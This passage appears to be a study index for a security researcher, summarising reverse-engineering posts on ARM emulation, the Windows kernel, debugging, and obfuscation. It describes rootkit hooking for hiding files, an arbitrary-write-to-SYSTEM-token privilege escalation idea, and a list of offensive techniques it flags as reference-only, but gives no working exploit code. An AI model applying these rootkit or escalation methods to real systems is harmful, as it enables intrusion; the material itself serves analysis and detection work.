- Cheat-sheet: `info reg $cpsr`, `print/x $lr`, `arm-linux-gnueabihf-objdump -d`, `qemu-arm -g 1234 -L /usr/arm-linux-gnueabi/ target` + `gdb-multiarch -ex "target remote :1234"`; refs Azeria Labs, Cutter
### Techniques, checks & commands
- Quick RE tells: odd branch target = Thumb; `PUSH {R4-R7,LR}`/`POP {...,PC}` frame; `LDRH` magic compare then table dispatch = packet command parser; check bounds (`CMP R2,#4; BGT`) then `LSLS R2,R2,#2` index scaling.
- Struct recovery method: tabulate every `[Rx,#off]` access per base register to build field offsets and types (LDRH=u16, LDR=u32).
- Self-modifying/JIT on ARM: SIGILL or stale code means missing cache sync.
- Emulation workflow for mobile native libs: `qemu-arm` user-mode with gdbserver port, attach gdb-multiarch.
### Maps to
- none directly; mobile-native-library RE background (skill `apk-redteam-pipeline` for APK native libs, `sec-88` Android/iOS sections).

## Practical Reverse Engineering Ch.3 - The Windows Kernel and Rootkit Analysis
source: https://3bdo-fathi.github.io/posts/practical-reverse-engineering-chapter-3/  ·  file: knowledge/3bdo-fathi/practical-reverse-engineering/practical-reverse-engineering-chapter-3.md
relevance: reference-only
### Topics (complete)
- Address-space split: x86 2/2 GB (or 3/1 with /3GB); x64 canonical user 0..0x00007FFF'FFFFFFFF, kernel 0xFFFF8000'... upward
- KPCR/KPRCB per CPU; FS (x86) / GS (x64, SWAPGS) access; current ETHREAD at GS:[0x188]; `__readgsqword`
- System call path: ntdll loads syscall id in EAX -> SYSCALL -> IA32_LSTAR (0xC0000082) -> KiSystemCall64 -> KeServiceDescriptorTable (table0 ntoskrnl, table1 win32k via Shadow) -> SYSRET
- SERVICE_DESCRIPTOR_TABLE struct (ServiceTableBase, counter, NumberOfServices, ParamTableBase)
- DeviceIoControl -> NtDeviceIoControlFile -> I/O manager builds IRP -> MajorFunction[IRP_MJ_DEVICE_CONTROL] -> IoCompleteRequest
- IRQL levels (PASSIVE 0, APC 1, DISPATCH 2, DIRQL 3-26, CLOCK/IPI, HIGH 31); paged access at >= DISPATCH => bugcheck 0x0A IRQL_NOT_LESS_OR_EQUAL
- Pools: NonPagedPoolNX vs PagedPool; MDLs (IoAllocateMdl, MmProbeAndLockPages, MmMapLockedPagesSpecifyCache, MmUnlockPages) inside __try/__except
- LIST_ENTRY circular lists, CONTAINING_RECORD macro, EPROCESS.ActiveProcessLinks
- Driver architecture: DriverEntry, MajorFunction table, IoCreateDevice, IoCreateSymbolicLink
- IOCTL buffering: METHOD_BUFFERED (SystemBuffer), IN/OUT_DIRECT (MDL), METHOD_NEITHER (raw pointers, needs ProbeForRead/Write, double-fetch/TOCTOU risk); CTL_CODE(DeviceType,Function,Method,Access)
- Sample A (x86 SSDT rootkit): clear CR0.WP (bit 16) to hook KiServiceTable; hook NtQueryDirectoryFile to hide "rootkit_" prefixed files by patching NextEntryOffset in FILE_BOTH_DIR_INFORMATION chain; alt: map SSDT through RWX MDL
- Sample B (x64 driver): PatchGuard blocks SSDT edits -> uses PsSetCreateProcessNotifyRoutineEx (block launch via CreationStatus=STATUS_ACCESS_DENIED), and raw IRP IRP_MJ_SET_INFORMATION/FileDispositionInformation to force-delete locked files bypassing minifilters
- Exercise 1: METHOD_NEITHER IOCTL 0x222003 arbitrary write-what-where; exploit idea = overwrite EPROCESS.Token with SYSTEM token (PID 4) for LPE
- Exercise 2: detecting DKOM-hidden processes via thread lists (KPRCB DispatcherReadyListHead, ETHREAD.ThreadsProcess), PspCidTable, CR3 tracking
- WinDbg cheat-sheet: `!process 0 0`, `!process 0 4 <proc>`, `!drvobj <name> 2`, `k/kv/kb`, `!irp <addr>`; refs HEVD, System Informer, Windows Internals
### Techniques, checks & commands
- Driver audit checklist: find IRP_MJ_DEVICE_CONTROL handler; decode IOCTL (`ioctl & 3` = method); METHOD_NEITHER without Probe*/SEH = LPE candidate; look for user-controlled pointer writes (what-where), double-fetch, missing size checks.
- Rootkit detection checklist: compare DriverObject->MajorFunction pointers to owning module (`!drvobj X 2`); cross-view process list vs thread scan vs PspCidTable; verify SSDT entries point into ntoskrnl/win32k.
- Floor: rootkit/BYOVD/arbitrary-write exploitation content is local-OS malware/exploitation; reference-only.
### Maps to
- none.

## Practical Reverse Engineering Ch.4 - Windows Debugging and Automation
source: https://3bdo-fathi.github.io/posts/practical-reverse-engineering-chapter-4/  ·  file: knowledge/3bdo-fathi/practical-reverse-engineering/practical-reverse-engineering-chapter-4.md
relevance: reference-only
### Topics (complete)
- DbgEng architecture: WinDbg/CDB/NTSD frontends over dbgeng.dll (user + kernel mode)
- Symbols: `.sympath srv*C:\Symbols*https://msdl.microsoft.com/download/symbols`; `.reload /f`
- MASM vs C++ expression evaluators (radix, poi() vs *ptr, struct access, casts); `?`, `??`, `@@c++()`
- Packed-PE lifecycle (stub -> anti-debug PEB.BeingDebugged check -> decrypt/decompress -> resolve imports -> relocations -> tail jump to OEP)
- Process/thread control: `~* k`, `~2s`, `~1f; ~0u`, `!peb`, `!teb`
- Event filters: `sxe ld:kernel32.dll`, `sxe ct`, `sxd cpr`, `sxr`
- Memory commands: db/dd/dq/du/da/dps, eb, s -a / s -b, dt (incl. -r1, PEB fields)
- Breakpoints: software `bp` (INT3 0xCC) vs hardware `ba e|w|r <len> addr` (DR0-DR3); scripted conditional bp with `.if`, `$spat`, `as /mu`, `gc`
- Scripting: pseudo-registers ($ip, $ra, $retreg, $csp, $peb, $teb, $t0-$t19), aliases, `.for`, `.while`, `.foreach`
- Practical script 1: automated UPX unpacker (read ImageBase from PEB, find AddressOfEntryPoint, step to POPAD 0x61, then tail JMP 0xE9, reach OEP, `.writemem` dump)
- Practical script 2: file I/O monitor via `bu kernel32!CreateFileW` logging lpFileName/access/disposition
- DbgEng C++ SDK: extension exports DebugExtensionInitialize/Uninitialize + `HRESULT CALLBACK cmd(PDEBUG_CLIENT, PCSTR)`; IDebugClient/Control/DataSpaces/Symbols; sample `!dumpstrings`
- Exercise 1: MASM `[esp+4]` is grouping not dereference; use `poi(esp+4)` or `?? *(unsigned int*)(@esp+4)`
- Exercise 2: XOR string decryptor tracing: bp at function, save return address, one-shot `bp /1 @$t0` printing `%ma` of EAX
- Cheat-sheet rows (hw bp `ba r4`, conditional CreateFileW, unpack loop, `da /c 64 poi(esp+4)`); refs PyKd, ScyllaHide, UPX
### Techniques, checks & commands
- Unpack workflow: break at packed EP, find POPAD then the far JMP, step into OEP, dump with `.writemem path base size`, then fix imports (Scylla).
- Hardware write bp on a section catches the unpacker writing decrypted bytes: `ba w 4 <addr>`.
- Dynamic string recovery: breakpoint on decrypt routine entry, capture return address, print result at return.
- Anti-debug indicators to look for: `PEB.BeingDebugged`, `CheckRemoteDebuggerPresent`, RDTSC timing deltas; use ScyllaHide to hide.
- Relevant to web BB only for obfuscated JS/WASM reversing analogies (dynamic breakpoint-on-return approach), otherwise reference.
### Maps to
- none directly; analogous methodology to `methodology/cards/vuln/wasm-linear-memory-template-overwrite-xss.md` is only conceptual.

## Practical Reverse Engineering Ch.5 - Software Obfuscation and Deobfuscation
source: https://3bdo-fathi.github.io/posts/practical-reverse-engineering-chapter-5/  ·  file: knowledge/3bdo-fathi/practical-reverse-engineering/practical-reverse-engineering-chapter-5.md
relevance: reference-only
### Topics (complete)
- White-box attack context (WBAC) and Barak et al. impossibility result; obfuscation as economic deterrence
- Semantic equivalence O(P)=P'; data obfuscation: constant unfolding, Mixed Boolean-Arithmetic (MBA) identities
- Control obfuscation: instruction indirection (PUSH-RET, CALL-POP), opaque predicates (always-true, always-false, indeterminate)
- CFG flattening (Wang model): state variable + central switch dispatcher
- VM-based protectors (VMProtect/Themida): bytecode, virtual registers, fetch/decode/handler-table dispatch loop
- Deobfuscation: dead code / dead store elimination (UD chains), constant propagation/folding, program slicing
- Symbolic execution + SMT (Z3) to prove MBA equivalence and solve predicates
- Case study: Quetz keygenme (CFF + constant encoding + custom VM with 8 virtual regs, 24 handlers; serial format XXXX-XXXX-XXXX-XXXX, turning-grille permutation, MT19937 seeded from first block, XOR-with-PRNG vs fixed checksums) and a Python keygen
- Exercise 1: opaque predicate `xor eax,eax; jz` (always taken) -> abstract interpretation rewrites jz to jmp, dead bytes removed (Miasm/Metasm)
- Exercise 2: unflattening with angr: find dispatcher by highest in/out degree, identify state variable, symbolically execute each block, resolve successor state(s) via Z3, patch with direct JMP/Jcc
- Cheat-sheet: CFF -> angr/Triton; opaque predicates -> Miasm/Ghidra P-Code; MBA -> Z3, Arybo, D-810; VM -> Triton/Qiling; refs Collberg taxonomy, Eyrolles thesis, Qiling
### Techniques, checks & commands
- MBA identities: x+y = (x^y)+2*(x&y); x^y = (x|y)-(x&y); x-y = (x^~y)+1+2*(~x&y); prove with Z3: `solver.add(mba != expected)` -> `unsat` means equivalent.
- Opaque predicate invariants: x^2+x always even (`test al,1; jnz` never taken); 7 never divides x^7-x+1.
- Spotting CFF: one block with very high in/out degree, `while(state!=EXIT) switch(state)` pattern, randomized state constants.
- Spotting VM: `movzx eax,byte ptr [esi]; inc esi; mov edx,[ebx+eax*4]; jmp edx` dispatcher; handlers ending in `jmp dispatch`.
- Web-BB analogy: heavily obfuscated JS (array-rotation string tables, control-flow flattened switch loops, opaque predicates) is reversed with the same moves (dynamic tracing, constant propagation, AST rewrite); see bb-js-drift-check / bb-doctrine-recon for JS mining.
### Maps to
- none as card; conceptual link to JS-bundle deobfuscation in skill `bb-doctrine-recon`.

## Bucket summary (ecppt-re)
- posts covered: 15/15 (eCPPT parts 1-10; Practical RE chapters 1-5), all read fully
- new-card candidates: Binary exploitation / stack-BOF + SEH reference (Parts 1-2, low web value); Windows kernel/driver IOCTL auditing (Ch.3); obfuscation/deobfuscation primitives (Ch.5, conceptual tie to JS bundle deobfuscation); Windows/Linux local privesc checklists (Part 5); AD/Kerberos attack reference (Part 4); pivoting/tunnelling reference (Part 6). All infra/RE; no matching web card exists and none is web-BB core.
- arsenal candidates: none
- floor flags (mark reference-only): Part 9 phishing/GoPhish against real employees, VBA macro and HTA weaponization, HTML smuggling + MOTW ISO bypass; Part 7 C2 infrastructure, redirectors, domain fronting, Empire/Starkiller; Part 10 AMSI memory patch, in-memory cradles, Invoke-Obfuscation, Invoke-Mimikatz/Shellcode injection; Part 4 Kerberoast/AS-REP/DCSync/Golden-Silver tickets/PtH/PtT (credential theft and forging); Part 3 Responder/ntlmrelayx poisoning of real users; Part 5 privesc and Part 6 lateral movement/pivoting (Floor: no lateral movement, no post-exploitation beyond proof); Ch.1 Sample J process injection and anti-VM; Ch.3 rootkit/SSDT hooking, force-delete via raw IRP, BYOVD/arbitrary kernel write; Ch.4 UPX unpacker and malware tracing is analysis-side (benign) but pairs with malware; Part 8 sqlmap --os-shell/--dump and reverse-shell log poisoning go beyond bounty proof limits (benign marker only).
